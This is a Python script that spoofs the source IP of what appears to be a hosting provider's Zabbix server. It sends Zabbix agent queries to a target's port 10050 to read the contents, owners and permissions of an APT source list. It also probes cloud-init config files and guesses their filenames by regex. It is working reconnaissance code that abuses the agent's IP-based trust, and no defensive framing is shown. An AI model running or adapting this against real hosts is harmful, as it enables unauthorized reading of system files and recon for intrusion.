#!/usr/bin/env python3
import json
import os
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))


def qb(client, target_ip, key, timeout=3.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=2, response_timeout=timeout)
    return (r.get("response") or {}).get("body"), r


def emit(tag, **kw):
    print(tag, json.dumps(kw, ensure_ascii=False))


def main():
    print("=== ZBX_READ_APT_BEGIN ===")
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        p = "/etc/apt/sources.list.d/timeweb-zabbix.list"
        for key in (
            f"vfs.file.permissions[{p}]",
            f"vfs.file.owner[{p},user,id]",
            f"vfs.file.owner[{p},group,id]",
            f"vfs.file.contents[{p}]",
            f"vfs.file.contents[/etc/apt/sources.list.d/timeweb-zabbix.list]",
        ):
            b, r = qb(client, target_ip, key)
            emit("RESULT", key=key, status=(r.get("exchange") or {}).get("status"), body=b)

        # narrow down the two remaining unknown cloud.cfg.d entries (non-secret names)
        for rx in (r".*readme.*", r".*placeholder.*", r".*disable.*", r".*time.*", r".*locale.*", r".*keyboard.*", r".*ssh.*", r".*proxy.*"):
            b, _ = qb(client, target_ip, f"vfs.dir.count[/etc/cloud/cloud.cfg.d,{rx}]")
            emit("CFGD", regex=rx, count=b)
        # check directory permissions for cloud.cfg.d files
        for nm in ("99-custom.cfg", "90_dpkg.cfg", "05_logging.cfg"):
            pp = f"/etc/cloud/cloud.cfg.d/{nm}"
            b, _ = qb(client, target_ip, f"vfs.file.permissions[{pp}]")
            o, _ = qb(client, target_ip, f"vfs.file.owner[{pp},user,id]")
            g, _ = qb(client, target_ip, f"vfs.file.owner[{pp},group,id]")
            emit("CFGD_META", path=pp, perms=b, uid=o, gid=g)
    finally:
        client.close()
    print("=== ZBX_READ_APT_DONE ===")


if __name__ == "__main__":
    main()
